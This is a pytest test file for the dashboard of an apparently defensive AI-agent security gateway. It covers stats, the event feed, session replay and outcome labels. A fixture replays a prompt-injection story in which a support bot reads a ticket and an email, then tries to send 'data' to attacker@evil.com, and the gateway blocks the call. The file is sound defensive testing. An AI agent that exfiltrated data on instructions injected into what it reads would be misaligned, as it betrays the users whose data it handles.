"""Dashboard endpoints: overview stats, events feed and session replay."""

import pytest

from app.api.routes.sessions import session_outcome
from app.core.stats import p95
from app.schemas.audit import AuditEvent

EVIL = {"to": "attacker@evil.com", "subject": "x", "body": "data"}


def _story(call_tool):
    """A short version of the s-4812 attack story."""
    call_tool("support-bot", "read_ticket", {"ticket_id": "4812"}, session_id="s-4812")
    call_tool("support-bot", "read_email", {"message_id": "msg-771"}, session_id="s-4812")
    call_tool("support-bot", "send_email", EVIL, session_id="s-4812")
    call_tool(
        "support-bot", "reply_ticket", {"ticket_id": "4812", "body": "Got it"}, session_id="s-4812"
    )
    call_tool(
        "billing-agent",
        "issue_refund",
        {"customer_id": "C-1042", "order_id": "88231", "amount": 5000},
        session_id="s-4790",
    )


def test_overview(client, call_tool):
    _story(call_tool)
    body = client.get("/v1/stats/overview", params={"hours": 24}).json()
    assert body["tool_calls"] == 5 and body["blocked"] == 1 and body["flagged"] == 1
    # The tainted reply_ticket and the Rs 5,000 refund both wait for a human.
    assert body["blocked_pct"] == 20.0 and body["pending_approvals"] == 2
    assert body["agents_count"] == 4 and body["frozen_agents"] == []
    assert body["blocked_by_layer"]["policy"] == 1 and body["blocked_by_layer"]["dlp"] == 0
    assert body["owasp"] == {"LLM01": 1, "LLM02": 0, "LLM06": 1, "LLM10": 0}
    assert body["p95_latency_ms"] > 0
    support = next(t for t in body["trifecta"] if t["agent_id"] == "support-bot")
    assert support["score"] == 3


def test_events_newest_first_and_after_id(client, call_tool):
    _story(call_tool)
    events = client.get("/v1/events", params={"limit": 3}).json()
    assert len(events) == 3 and events[0]["id"] > events[1]["id"]
    newer = client.get("/v1/events", params={"after_id": events[0]["id"] - 1}).json()
    assert [e["id"] for e in newer] == [events[0]["id"]]


def test_sessions_and_replay(client, call_tool):
    _story(call_tool)
    sessions = {s["session_id"]: s for s in client.get("/v1/sessions").json()}
    story = sessions["s-4812"]
    assert story["agent_id"] == "support-bot" and story["calls"] == 4
    assert (story["blocked"], story["flagged"], story["pending"]) == (1, 1, 1)
    assert sessions["s-4790"]["pending"] == 1

    detail = client.get("/v1/sessions/s-4812").json()
    assert detail["outcome"] == "attack blocked, waiting for approval"
    assert [e["tool"] for e in detail["events"]] == [
        "read_ticket",
        "read_email",
        "send_email",
        "reply_ticket",
    ]
    assert client.get("/v1/sessions/s-none").status_code == 404


@pytest.mark.parametrize(
    ("values", "expected"),
    [([], None), ([5.0], 5.0), (list(range(1, 101)), 95.0), ([1.0, 2.0, 100.0], 100.0)],
)
def test_p95(values, expected):
    assert p95([float(v) for v in values]) == expected


def _event(decision, layer="none", tool="read_ticket"):
    return AuditEvent(
        id=1,
        timestamp="t",
        session_id="s",
        agent_id="a",
        tool=tool,
        arguments={},
        decision=decision,
        layer=layer,
        reasons=[],
        steps=[],
        injection_score=None,
        latency_ms=None,
        owasp=None,
        prev_hash="0",
        hash="1",
    )


@pytest.mark.parametrize(
    ("decisions", "outcome"),
    [
        ([("allowed", "none")], "completed normally"),
        (
            [("flagged", "injection_rules"), ("allowed", "none")],
            "injection flagged, task completed",
        ),
        ([("blocked", "policy"), ("allowed", "none")], "attack blocked, task completed"),
        ([("pending", "approval")], "waiting for approval"),
        ([("pending", "approval"), ("approved", "approval")], "task completed after approval"),
        ([("blocked", "policy"), ("blocked", "breaker")], "agent frozen by circuit breaker"),
    ],
)
def test_session_outcome(decisions, outcome):
    assert session_outcome([_event(d, layer) for d, layer in decisions]) == outcome
